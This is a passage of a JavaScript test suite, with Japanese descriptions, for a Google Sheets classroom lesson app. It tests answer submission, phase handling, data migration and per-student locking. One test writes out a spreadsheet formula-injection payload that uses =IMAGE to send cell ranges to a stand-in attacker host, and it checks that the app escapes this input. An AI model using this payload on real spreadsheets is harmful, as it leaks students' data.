  h.context.console.warn = (...a) => warns.push(a.map(String).join(' '));
  h.context.console.log = (...a) => logs.push(a.map(String).join(' '));
  return { warns, logs };
}

test('submitLessonAnswer: 議論フェーズの送信は理由コード付きで WARNING に残る (文言は従来どおり)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 2);
  const { warns } = captureLogs(h);
  const res = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 2, numericX: 3, numericY: 3, reason: 'r', class: '6年4組' });
  assert.equal(res.success, false);
  assert.equal(res.message, 'いまは考えを送る時間ではありません');
  assert.equal(res.error, 'NOT_INPUT_PHASE');
  assert.equal(warns.length, 1);
  assert.match(warns[0], /\[lesson\/submit\] refused code=NOT_INPUT_PHASE .*clientPhase=2 serverPhase=2 role=discuss actor=chi…@ class=6年4組/);
});

test('submitLessonAnswer: フェーズのずれは client / server 両方のフェーズが記録される', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  advanceAsTeacher(h, lessonId, 3);
  const { warns } = captureLogs(h);
  const res = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'r' });
  assert.equal(res.error, 'PHASE_MISMATCH');
  assert.match(res.message, /^PHASE_CHANGED/);
  assert.match(warns[0], /code=PHASE_MISMATCH .*clientPhase=0 serverPhase=3/);
});

test('submitLessonAnswer: 受理したら書いたシートと行を INFO に残す (追記 / 置き直し)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const { warns, logs } = captureLogs(h);
  // in-memory の appendRow は行番号を返さないので getLastRow で補う
  const sheet = h.nativeSheets.get('phase1');
  const origAppend = sheet.appendRow;
  sheet.appendRow = (r) => { origAppend(r); return sheet; };
  assert.equal(submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '最初', class: '6年4組' }).success, true);
  assert.equal(submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: '置き直し', class: '6年4組' }).success, true);
  assert.equal(warns.length, 0);
  const ok = logs.filter(l => l.startsWith('[lesson/submit] ok'));
  assert.equal(ok.length, 2);
  assert.match(ok[0], /sheet=phase1 row=2 mode=append/);
  assert.match(ok[1], /sheet=phase1 row=2 mode=update/);
});

// =====================================================================
// 授業モードは自動アーカイブしない (教師が「授業終了」を押すまで終わらない)
// Why: 実態は 1 授業を複数クラス × 複数日で使う。最終回答から 4h / ボード非公開で終了させる
//   safety net (Form 経由の 1 コマ想定) が当たると、翌朝には授業が勝手に終わっている。
// =====================================================================

test('__maybeAutoArchiveLesson_: 授業モードは条件を満たしても archive しない (manual_end_only)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedThinkPhase(h, lessonId);
  h.context.getPublishedSheetData = () => ({ success: true, data: [{ rowIndex: 2, answer: 'r' }] });
  const tenMinAgo = new Date(Date.now() - 10 * 60 * 1000).toISOString();
  const res = h.context.__maybeAutoArchiveLesson_(
    { userId: 'u1', userEmail: 'teacher@example.com' },
    { activeLessonId: lessonId, currentLessonStartedAt: tenMinAgo }
  );
  assert.equal(res.archived, false);
  assert.equal(res.reason, 'manual_end_only');
  assert.equal(h.context.listLessons('u1').data.lessons.find(l => l.lessonId === lessonId).state, 'active');
});

test('__isManualEndLesson_: lesson 行が読めないときは終了させない側に倒す', () => {
  const h = loadContext();
  assert.equal(h.context.__isManualEndLesson_('missing'), true);
});

// =====================================================================
// 「出会う」に入る前にボードの cache を温める (2026-09-30 の 429 storm 対策)
// =====================================================================

test('advanceLessonPhase: 「出会う」(browse) に入るときだけ prewarmBoardDataCache_ を教師のクラスで呼ぶ', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  const calls = [];
  h.context.prewarmBoardDataCache_ = (uid, email, classes) => { calls.push({ uid, email, classes }); return { warmed: 2, failed: 0 }; };
  advanceAsTeacher(h, lessonId, 1);   // 考える → 出会う
  assert.equal(calls.length, 1);
  assert.equal(calls[0].uid, 'u1');
  assert.equal(calls[0].email, 'teacher@example.com');
  assert.deepEqual(calls[0].classes, ['6年1組']);
  advanceAsTeacher(h, lessonId, 2);   // 出会う → 議論する (児童はボードを読まない)
  assert.equal(calls.length, 1, 'browse 以外では温めない');
});

test('advanceLessonPhase: prewarm が落ちても切替は成功する', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.prewarmBoardDataCache_ = () => { throw new Error('quota'); };
  const res = advanceAsTeacher(h, lessonId, 1);
  assert.equal(res.data.activePhaseIndex, 1);
});

// =====================================================================
// 対象クラス (lessonJson.classes) が見せる範囲の唯一の定義 — 教師の回答一覧も同じ範囲 (2026-10-22)
// =====================================================================

function seedTwoClasses(h, lessonId) {
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  // 前日の学級 (6年4組) が答えたあと、今日の学級 (6年1組) に切り替えた状況を作る。
  h.setEmail('teacher@example.com');
  h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年4組']);
  submitAs(h, 'prev1@example.com', { lessonId, phaseIndex: 0, numericX: 1, numericY: 1, reason: 'a' });
  submitAs(h, 'prev2@example.com', { lessonId, phaseIndex: 0, numericX: 2, numericY: 2, reason: 'b' });
  h.setEmail('teacher@example.com');
  h.context.updateLessonDraft('u1', lessonId, 'classes', ['6年1組']);
  submitAs(h, 'today1@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: 'c' });
  h.setEmail('teacher@example.com');
}

test('対象クラス: 投稿のクラスは、対象が 1 つならサーバが入れる (端末の申告に頼らない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedTwoClasses(h, lessonId);
  const res = h.context.getLessonLiveAnswers('u1', lessonId, { allClasses: true });
  const byEmail = {};
  Array.from(res.data.rows).forEach(r => { byEmail[r.email] = r.class; });
  assert.equal(byEmail['prev1@example.com'], '6年4組');
  assert.equal(byEmail['today1@example.com'], '6年1組');
});

test('教師の回答一覧: 既定は対象クラスだけ。「すべてのクラス」で全学級。選択肢には前の学級も出る', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedTwoClasses(h, lessonId);
  const scoped = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.deepEqual(Array.from(scoped.data.rows).map(r => r.email), ['today1@example.com']);
  assert.deepEqual(Array.from(scoped.data.classes), ['6年1組']);
  assert.ok(Array.from(scoped.data.classesInData).includes('6年4組'), '選択肢用に前の学級も返す');
  assert.equal(scoped.data.allClasses, false);
  const all = h.context.getLessonLiveAnswers('u1', lessonId, { allClasses: true });
  assert.equal(Array.from(all.data.rows).length, 3);
  assert.notEqual(scoped.data.sig, all.data.sig, '範囲が違えば sig も違う (切替直後に「変更なし」にしない)');
});

test('教師の回答一覧: 「未提出」も対象クラスだけで数える (前の学級を未提出に出さない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  seedTwoClasses(h, lessonId);
  advanceAsTeacher(h, lessonId, 3); // もう一度考える
  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  const pending = Array.from(res.data.pending || []).map(p => p.email);
  assert.deepEqual(pending, ['today1@example.com']);
});

test('submitLessonAnswer: シートが読めなかったときは「混み合っています」', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  h.context.authorizationScopeFailureSeen_ = () => false;
  h.nativeSheets.forEach((sh) => { sh.getDataRange = () => ({ getValues: () => [] }); });
  const res = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'a' });
  assert.equal(res.error, 'SHEET_READ_FAILED');
});

// =====================================================================
// 回答一覧: ボードにつながっていない授業のシートは読まない (2026-10-28 の理科、13 秒おきに失敗)
// =====================================================================

test('getLessonLiveAnswers: ボードが別の授業につながっていれば、シートを読まずに onBoard:false を返す', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  let reads = 0;
  h.nativeSheets.forEach((sh) => { const orig = sh.getDataRange; sh.getDataRange = function () { reads++; return orig.apply(this, arguments); }; });
  h.context.getUserConfig = () => ({ success: true, config: { activeLessonId: 'lesson_other' } });
  const res = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(res.success, true);
  assert.equal(res.data.onBoard, false);
  assert.equal(res.data.boardLessonId, 'lesson_other');
  assert.equal(reads, 0, '回答シートを読まない');
});

test('getLessonLiveAnswers: ボードにつながっていれば従来どおり読む / config が読めないときも読む', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getUserConfig = () => ({ success: true, config: { activeLessonId: lessonId } });
  const on = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.equal(on.success, true);
  assert.notEqual(on.data.onBoard, false);
  assert.ok(Array.isArray(on.data.rows));
  h.context.getUserConfig = () => ({ success: false });
  const unknown = h.context.getLessonLiveAnswers('u1', lessonId);
  assert.notEqual(unknown.data.onBoard, false, '分からないときは止めない');
});

// =====================================================================
// 回答シートの名前: 授業ごとにスプレッドシートを作らず、
//   先生のスプレッドシート (DATABASE_SPREADSHEET_ID) に「授業名｜番号 フェーズ名」のシートを足す
// =====================================================================

function useRealSheetNames(h) {
  h.context.__nativeSheetName_ = h.context.__realNativeSheetName_;
  h.context.SpreadsheetApp.create = () => { throw new Error('授業ごとに SpreadsheetApp.create を呼ばない'); };
}

test('回答シート: native の回答シートは先生のスプレッドシートに授業名つきで作られる', () => {
  const h = loadContext();
  useRealSheetNames(h);
  startNativeLesson(h);
  assert.deepEqual(Array.from(h.nativeSheets.keys()), [
    'ロレンゾの友達｜1 考える', 'ロレンゾの友達｜2 出会う', 'ロレンゾの友達｜3 議論する',
    'ロレンゾの友達｜4 もう一度考える', 'ロレンゾの友達｜5 ふりかえる'
  ]);
  const lessonJson = JSON.parse(h.lessonsSheet._data[1][10]);
  assert.equal(lessonJson.nativeSpreadsheetId, 'native_ss_1');
  assert.equal(Array.from(lessonJson.phases).every(p => p.spreadsheetId === 'native_ss_1'), true);
  // 列は本体の native シートと同じ (ボード・見取りが無分岐で読める)。
  assert.deepEqual(Array.from(h.nativeSheets.get('ロレンゾの友達｜1 考える')._data[0]),
    ['タイムスタンプ', 'メールアドレス', 'クラス', '名前', '横軸', '縦軸', '理由', '加わったこと']);
  // 実行者 = 先生 = 持ち主なので、addEditor も要らない。
  assert.deepEqual(Array.from(h.editorsAdded), []);
});

test('回答シート: 同じ名前の授業 (複製など) はシートが混ざらないよう「（2）」を付ける', () => {
  const h = loadContext();
  useRealSheetNames(h);
  startNativeLesson(h);
  // 1 つ目を終えてから、同じ名前の授業をもう 1 つ始める。
  const first = JSON.parse(h.lessonsSheet._data[1][10]);
  h.context.endLesson('u1', h.lessonsSheet._data[1][0]);
  startNativeLesson(h);
  const names = Array.from(h.nativeSheets.keys());
  assert.ok(names.includes('ロレンゾの友達（2）｜1 考える'), names.join(' / '));
  assert.equal(first.nativeSheetPrefix, 'ロレンゾの友達');
});

// =====================================================================
// 引っ越し (Migration.js): 共有の本体の授業を先生専用の配置へ取り込む
// =====================================================================

const MIGRATION_SOURCE = fs.readFileSync(path.resolve(__dirname, '../src/Migration.js'), 'utf8');

// 先生のスプレッドシート (db-id) と、元の授業の回答スプレッドシート (old-native) を用意する。
function loadMigration() {
  const h = loadContext();
  vm.runInContext(MIGRATION_SOURCE, h.context, { filename: 'Migration.js' });
  const dbSheets = new Map();
  const makeSs = (id, sheets) => ({
    getId: () => id,
    getSheets: () => Array.from(sheets.values()),
    getSheetByName: (n) => sheets.get(n) || null,
    deleteSheet: (s) => { for (const [k, v] of sheets) if (v === s) sheets.delete(k); }
  });
  const dbSs = makeSs('db-id', dbSheets);
  const oldSheets = new Map();
  const oldSs = makeSs('old-native', oldSheets);
  const addOldSheet = (name, rows) => {
    const s = createSheet(['タイムスタンプ', 'メールアドレス', 'クラス', '名前', '横軸', '縦軸', '理由', '加わったこと'], name);
    rows.forEach(r => s._data.push(r));
    // copyTo: 先生のスプレッドシートに「〜のコピー」として足し、setName で名前を変えられる。
    s.copyTo = (dest) => {
      let curName = name + ' のコピー';
      const copy = createSheet([], curName);
      copy._data.length = 0;
      s._data.forEach(r => copy._data.push(r.slice()));
      copy.getName = () => curName;
      copy.setName = (n) => { dbSheets.delete(curName); curName = n; dbSheets.set(n, copy); return copy; };
      copy.getParent = () => dest;
      dbSheets.set(curName, copy);
      return copy;
    };
    oldSheets.set(name, s);
  };
  h.context.getCachedProperty_ = (k) => ({ DATABASE_SPREADSHEET_ID: 'db-id', ADMIN_EMAIL: 'teacher@example.com' })[k] || null;
  h.context.__nativeSheetName_ = h.context.__realNativeSheetName_;
  h.context.SpreadsheetApp.openById = (id) => (id === 'db-id' ? dbSs : id === 'old-native' ? oldSs : null);
  const responses = () => h.context.openDatabase().getSheetByName('lesson_responses')._data;
  return { h, dbSheets, addOldSheet, responses };
}

function exportedNativeLesson() {
  return {
    lessonId: 'lesson_old_1', userId: 'old-uid', name: 'てこのはたらき', state: 'completed',
    createdAt: '2026-10-27T00:00:00.000Z', startedAt: '2026-10-28T00:00:00.000Z', endedAt: '2026-10-28T03:00:00.000Z',
    lessonJson: {
      template: 'dialogue-reconsider-5phase', inputMode: 'native', classes: ['6年1組'],
      nativeSpreadsheetId: 'old-native',
      phases: [
        { name: '考える', screenRole: 'input', spreadsheetId: 'old-native', sheetName: 'phase1' },
        { name: '出会う', screenRole: 'browse', spreadsheetId: 'old-native', sheetName: 'phase2' },
        { name: 'もう一度考える', screenRole: 'reinput' }   // まだ始めていない
      ],
      profileTransitions: [{ ts: 't', from: null, to: 0 }, { ts: 't', from: 0, to: 1 }],
      snapshots: [{
        phaseIndex: 0, phaseName: '考える', rowCount: 2, sheet: 'lesson_responses', startRow: 40,
        rows: [
          { rowIndex: 2, timestamp: '2026-10-28T00:10:00Z', class: '6年1組', answer: 2, reason: 'r1', numericX: 2, numericY: 4 },
          { rowIndex: 3, timestamp: '2026-10-28T00:11:00Z', class: '6年1組', answer: 5, reason: 'r2', numericX: 5, numericY: 1 }
        ]
      }]
    }
  };
}

test('引っ越し: 授業モードの授業を、先生のスプレッドシートとアーカイブごと取り込む', () => {
  const { h, dbSheets, addOldSheet, responses } = loadMigration();
  addOldSheet('phase1', [['t', 'a@x', '6年1組', '', 2, 4, 'r1', '']]);
  addOldSheet('phase2', []);
  const before = responses().length;
  const res = h.context.migrateImportLesson_(exportedNativeLesson());
  assert.equal(res.success, true, res.message);
  assert.equal(res.data.sheets, 2);
  assert.equal(res.data.archiveRows, 2);
  // 回答シートは「授業名｜番号 フェーズ名」で先生のスプレッドシートへ (中身ごと)
  assert.deepEqual(Array.from(dbSheets.keys()), ['てこのはたらき｜1 考える', 'てこのはたらき｜2 出会う']);
  assert.equal(dbSheets.get('てこのはたらき｜1 考える')._data[1][6], 'r1');
  // 授業の行: 持ち主はこの配置の先生、参照先は新しいシート、元の場所は meta に残る
  const row = h.lessonsSheet._data[h.lessonsSheet._data.length - 1];
  assert.equal(row[0], 'lesson_old_1');
  assert.equal(row[1], 'u1');
  const lj = JSON.parse(row[10]);
  assert.equal(lj.nativeSpreadsheetId, 'db-id');
  assert.equal(lj.phases[0].sheetName, 'てこのはたらき｜1 考える');
  assert.equal(lj.phases[2].sheetName, undefined, '始めていないフェーズはそのまま');
  assert.equal(lj.meta.migratedFrom.nativeSpreadsheetId, 'old-native');
  // アーカイブは lesson_responses に書き直し、snapshot にはポインタだけ
  assert.equal(responses().length, before + 2);
  assert.equal(lj.snapshots[0].rows.length, 0);
  assert.equal(lj.snapshots[0].rowCount, 2);
  assert.equal(lj.snapshots[0].startRow, before + 1);
});

test('引っ越し: 同じ授業をもう一度流しても二重にならない', () => {
  const { h, dbSheets, addOldSheet, responses } = loadMigration();
  addOldSheet('phase1', []);
  addOldSheet('phase2', []);
  h.context.migrateImportLesson_(exportedNativeLesson());
  const rowsBefore = h.lessonsSheet._data.length;
  const respBefore = responses().length;
  const res = h.context.migrateImportLesson_(exportedNativeLesson());
  assert.equal(res.success, true);
  assert.equal(res.data.skipped, true);
  assert.equal(h.lessonsSheet._data.length, rowsBefore);
  assert.equal(responses().length, respBefore);
  assert.equal(dbSheets.size, 2);
});

test('引っ越し: 読み戻せていないアーカイブがあれば止め、その回に写したシートは消す', () => {
  const { h, dbSheets, addOldSheet } = loadMigration();
  addOldSheet('phase1', []);
  addOldSheet('phase2', []);
  const lesson = exportedNativeLesson();
  lesson.lessonJson.snapshots[0].rows = [];   // 元で読み戻せなかった (rowCount は 2 のまま)
  const rowsBefore = h.lessonsSheet._data.length;
  const res = h.context.migrateImportLesson_(lesson);
  assert.equal(res.success, false);
  assert.equal(res.error, 'MIGRATION_FAILED');
  assert.equal(dbSheets.size, 0, '写したシートが残っている');
  assert.equal(h.lessonsSheet._data.length, rowsBefore, '授業の行を書いてはいけない');
});

// 別のスプレッドシート (授業 1 つ専用の試作) の回答を、引っ越した授業のフェーズへ足す。
function loadAnswerImport() {
  const m = loadMigration();
  m.addOldSheet('phase1', [['2026-10-28T01:00:00.000Z', 'one@x', '6年1組', '', 2, 4, '1組の分', '']]);
  m.addOldSheet('phase2', []);
  m.h.context.migrateImportLesson_(exportedNativeLesson());
  // 試作の列: 授業モードと同じ 8 列 + HIGHLIGHT。学級は切り替え忘れで「6年1組」、時刻は 7 時間早い。
  const bound = createSheet(['タイムスタンプ', 'メールアドレス', 'クラス', '名前', '横軸', '縦軸', '理由', '加わったこと', 'HIGHLIGHT'], 'phase1');
  bound._data.push(['2026-10-28T19:38:00.000Z', 'a@x', '6年1組', '', 1, 2, '最初', '', '']);
  bound._data.push(['2026-10-28T19:39:00.000Z', 'b@x', '6年1組', '', 3, 3, 'b', '', '']);
  bound._data.push(['2026-10-28T19:40:00.000Z', 'A@x', '6年1組', '', 5, 5, '送り直し', '', '']);
  bound._data.push(['2026-10-28T19:41:00.000Z', '', '6年1組', '', 4, 4, 'メール無し', '', '']);
  const boundSs = { getId: () => 'bound', getSheetByName: (n) => (n === 'phase1' ? bound : null) };
  const openById = m.h.context.SpreadsheetApp.openById;
  m.h.context.SpreadsheetApp.openById = (id) => (id === 'bound' ? boundSs : openById(id));
  const params = (extra) => Object.assign({
    lessonId: 'lesson_old_1', sourceSpreadsheetId: 'bound',
    sheets: [{ sourceSheet: 'phase1', phaseIndex: 0 }],
    classMap: { '6年1組': '6年2組' }, shiftMinutes: 420
  }, extra || {});
  return Object.assign(m, { dest: () => m.dbSheets.get('てこのはたらき｜1 考える')._data, params });
}

test('回答の合流: 学級と時刻を直して足し、同じ児童の送り直しは最後の 1 行だけ', () => {
  const { h, dest, params } = loadAnswerImport();
  const res = h.context.migrateImportLessonAnswers_(params());
  assert.equal(res.success, true, res.message);
  const s = res.data.sheets[0];
  assert.equal(s.sourceRows, 4);
  assert.equal(s.imported, 2);
  assert.equal(s.noEmail, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(s.classes)), { '6年2組': 2 });
  const added = dest().slice(2);
  assert.equal(added.length, 2);
  assert.equal(added[0].length, 8, '授業モードの 8 列だけ書く (HIGHLIGHT は持ち込まない)');
  assert.deepEqual(JSON.parse(JSON.stringify(added.map(r => [r[0], r[2], r[6]]))), [
    ['2026-10-29T02:40:00.000Z', '6年2組', '送り直し'],
    ['2026-10-29T02:39:00.000Z', '6年2組', 'b']
  ]);
  assert.equal(dest()[1][6], '1組の分', '元からある行には触らない');
  assert.deepEqual(Array.from(h.cacheBumps.slice(-1)), ['u1'], 'ボードの cache を新しくする');
  // 応答に児童のメール・本文を載せない
  assert.ok(!/a@x|b@x|送り直し/.test(JSON.stringify(res)));
});

test('回答の合流: 試しに数えるだけなら書かず、もう一度流しても二重にならない', () => {
  const { h, dest, params } = loadAnswerImport();
  const before = dest().length;
  const dry = h.context.migrateImportLessonAnswers_(params({ dryRun: true }));
  assert.equal(dry.success, true, dry.message);
  assert.equal(dry.data.sheets[0].imported, 2);
  assert.equal(dest().length, before, 'dryRun で書いてはいけない');
  h.context.migrateImportLessonAnswers_(params());
  const again = h.context.migrateImportLessonAnswers_(params());
  assert.equal(again.data.sheets[0].imported, 0);
  assert.equal(again.data.sheets[0].alreadyThere, 2);
  assert.equal(dest().length, before + 2);
});

test('フォームの授業のフェーズ: 作ったフォームの割り当てを渡し、持っていない古いフェーズは割り当てに触れない', () => {
  const h = loadContext();
  const lessonJson = { inputMode: 'form', phases: [] };
  const withMapping = { name: '議論のまえ', formTemplate: 'numberline', spreadsheetId: 'f1', sheetName: 'フォームの回答 1',
    columnMapping: { email: 1, class: 2, name: 3, answer: 4, numericX: 4, reason: 5 } };
  const legacy = { name: '議論のあと', formTemplate: 'numberline', spreadsheetId: 'f2', sheetName: 'フォームの回答 1' };
  lessonJson.phases = [withMapping, legacy];
  assert.equal(h.context.__buildPhaseConfigPatch_(withMapping, lessonJson, 'l1').columnMapping.numericX, 4);
  assert.equal('columnMapping' in h.context.__buildPhaseConfigPatch_(legacy, lessonJson, 'l1'), false,
    '空の組を渡すと保存の検証で落ちる (授業を始められない)');
});

test('__boardPatchForPhase_: フォームのフェーズは列の割り当てをそのときの回答シートから決め直す', () => {
  const h = loadContext();
  const analyzed = [];
  h.context.getColumnAnalysis = (ssId, sheetName) => {
    analyzed.push(ssId);
    // 先生が customizeForm で質問を足した後の並び (理由が 1 列ずれた)
    return { success: true, mapping: { email: 1, class: 2, name: 3, answer: 4, numericX: 4, reason: 6 } };
  };
  const lessonJson = { inputMode: 'form', phases: [] };
  const phase = { name: '議論のあと', formTemplate: 'numberline', spreadsheetId: 'f2', sheetName: 'フォームの回答 1',
    columnMapping: { email: 1, class: 2, name: 3, answer: 4, numericX: 4, reason: 5 } };
  lessonJson.phases = [phase];
  const patch = h.context.__boardPatchForPhase_(phase, lessonJson, 'l1');
  assert.deepEqual(analyzed, ['f2']);
  assert.equal(patch.columnMapping.reason, 6, '覚えた割り当てではなく、いまのシートの割り当て');
  // 決め直せない (answer が決まらない) ときは覚えた割り当てを使う
  h.context.getColumnAnalysis = () => ({ success: true, mapping: { reason: 5 } });
  assert.equal(h.context.__boardPatchForPhase_(phase, lessonJson, 'l1').columnMapping.reason, 6);
});

test('__boardPatchForPhase_: 授業モードのフェーズはシートを読まない (列は決まっている)', () => {
  const h = loadContext();
  let analyzed = 0;
  h.context.getColumnAnalysis = () => { analyzed++; return { success: false }; };
  const draft = h.context.createLessonDraft('u1', 'ロレンゾ', 'dialogue-reconsider-5phase');
  const lessonJson = draft.data.lesson.lessonJson;
  lessonJson.phases.forEach((p, i) => { p.spreadsheetId = 'native_ss_1'; p.sheetName = 'phase' + (i + 1); });
  h.context.__boardPatchForPhase_(lessonJson.phases[0], lessonJson, 'l1');
  assert.equal(analyzed, 0);
});

test('submitLessonAnswer: = で始まる理由や名前は数式にせず、文字としてシートに書く', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const res = submitAs(h, 'child1@example.com', {
    lessonId, phaseIndex: 0, numericX: 4, numericY: 2,
    reason: '=IMAGE("https://attacker.example/?d="&TEXTJOIN(",",TRUE,B2:D200))', name: '+太郎'
  });
  assert.equal(res.success, true, res.message);
  const row = h.nativeSheets.get('phase1')._data[1];
  assert.equal(row[6].startsWith("'="), true, '理由は ' + "'" + ' 付き');
  assert.equal(row[3], "'+太郎");
  assert.equal(h.context.__plainTextCell_('ふつうの理由'), 'ふつうの理由', 'ふつうの文はそのまま');
});

test('submitLessonAnswer: 行を足したら行数の覚えを捨てる (送った回答がボードにすぐ出る)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const dropped = [];
  h.context.invalidateSheetRowCountCache_ = (ss, name) => dropped.push(name);
  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'a' });
  assert.deepEqual(dropped, ['phase1']);
  submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 2, reason: 'b' });
  assert.deepEqual(dropped, ['phase1'], '送り直し (行の更新) では行数は変わらないので捨てない');
});

// 2026-11-09 レビュー #4: 「自分の行を探す → 足すか書き換える」を授業・フェーズ・児童ごとの lock で包む。
test('submitLessonAnswer: 授業・フェーズ・児童ごとの lock を取り、回答の削除中 (行の並びの lock) は書かない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const calls = [];
  h.context.answerSheetStructLockKey_ = (ss, name) => `struct:${ss}:${name}`;
  h.context.acquireCacheLock_ = (key, opts) => { calls.push({ key, opts }); return 'tok'; };
  const released = [];
  h.context.releaseCacheLock_ = (key, tok) => released.push([key, tok]);

  const res = submitAs(h, 'Child1@Example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'A' });
  assert.equal(res.success, true);
  assert.equal(calls.length, 1);
  assert.equal(calls[0].key, `lesson_submit:${lessonId}:0:child1@example.com`, '児童ごと (大小文字をそろえる)');
  assert.equal(calls[0].opts.blockedBy.length, 1);
  assert.match(calls[0].opts.blockedBy[0], /^struct:/, '削除中は待つ');
  assert.deepEqual(released, [[calls[0].key, 'tok']], '書いたら外す');
});

test('submitLessonAnswer: lock が取れなければ書かずに断る (二重タップで同じ児童の行が 2 つできない)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  h.context.answerSheetStructLockKey_ = () => 'struct';
  h.context.acquireCacheLock_ = () => null;   // 同じ児童の別の送信が書いている最中
  h.context.releaseCacheLock_ = () => {};
  const before = h.nativeSheets.get('phase1')._data.length;
  const res = submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'A' });
  assert.equal(res.success, false);
  assert.equal(res.error, 'SUBMIT_BUSY');
  assert.equal(h.nativeSheets.get('phase1')._data.length, before, '行を足さない');
});

// 2026-12-02 (公開授業のあとの候補 3): 書いた行を確定してから lock を放す。
//   Apps Script は書き込みを実行の終わりまでためることがあり、確定前に放すと、待っていた同じ児童の
//   送り直しが「まだ行が無い」と読んで 2 行目を足しうる。
test('submitLessonAnswer: 足したときも書き換えたときも、lock を放す前に書き込みを確定する (flush)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  const events = [];
  h.context.acquireCacheLock_ = () => 'tok';
  h.context.releaseCacheLock_ = () => events.push('release');
  h.context.SpreadsheetApp.flush = () => events.push('flush');

  assert.equal(submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 4, numericY: 2, reason: 'A' }).success, true);
  assert.deepEqual(events, ['flush', 'release'], '足した行 (append)');
  events.length = 0;
  assert.equal(submitAs(h, 'child1@example.com', { lessonId, phaseIndex: 0, numericX: 3, numericY: 2, reason: 'B' }).success, true);
  assert.deepEqual(events, ['flush', 'release'], '書き換えた行 (update)');
  const rows = h.nativeSheets.get('phase1')._data.slice(1).filter((r) => r[1] === 'child1@example.com');
  assert.equal(rows.length, 1, '同じ児童の行は 1 つ');
});

// 2026-12-02 (候補 6): フェーズを離れるときの記録を取り損ねたら、成功の応答に印を載せる。
test('advanceLessonPhase / endLesson: 記録を取り損ねたら reason: RECORD_CAPTURE_FAILED を返す (授業は進む)', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getPublishedSheetData = () => ({ success: false, error: 'quota' });   // ボードの読みが落ちた
  const adv = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(adv.success, true, '切替は止めない');
  assert.equal(adv.data.activePhaseIndex, 1);
  assert.equal(adv.reason, 'RECORD_CAPTURE_FAILED');
  assert.equal(adv.recordPhaseIndex, 0, '取り損ねたのは「考える」の記録');

  // 「出会う」を離れて終える: 出会うは「考える」を取り直すので、ここでも記録を取る。
  const end = h.context.endLesson('u1', lessonId);
  assert.equal(end.success, true, '終了も止めない');
  assert.equal(end.reason, 'RECORD_CAPTURE_FAILED');
});

test('advanceLessonPhase: 記録が取れたときは reason を載せない', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.__writeArchiveRows_ = (_id, _idx, rows) => ({ sheet: 'lesson_responses', startRow: 2, rowCount: rows.length });
  const adv = h.context.advanceLessonPhase('u1', lessonId, 'next');
  assert.equal(adv.success, true);
  assert.equal(adv.reason, undefined);
  assert.equal(adv.error, undefined, 'success の応答に error を載せない');
});

// =====================================================================
// 名前はサーバが決める (2026-11-09 レビュー #18: ほかの児童の名前で投稿できた)
//   名簿は無いので、この授業の回答シートにある「メール → 名前」の対応を使う。
// =====================================================================

// 名前の列 (0-based 3) を、メールごとに取り出す。
function namesByEmail(sheet) {
  const out = {};
  sheet._data.slice(1).forEach((r) => { out[r[1]] = r[3]; });
  return out;
}
const think = (lessonId, extra) => Object.assign({ lessonId, phaseIndex: 0, numericX: 3, numericY: 3, reason: '理由' }, extra);
const rethink = (lessonId, extra) => Object.assign({ lessonId, phaseIndex: 3, numericX: 2, numericY: 4, reason: '理由' }, extra);

test('名前: ほかのメールにひも付いた名前では投稿できない (NAME_TAKEN)。書き方を変えても同じ', () => {
  const h = loadContext();
  const lessonId = startNativeLesson(h);
  h.context.getConfigOrDefault = withActiveLesson(lessonId);
  assert.equal(submitAs(h, 'a@example.com', think(lessonId, { name: 'あおい' })).success, true);

  const sheet = h.nativeSheets.get('phase1');
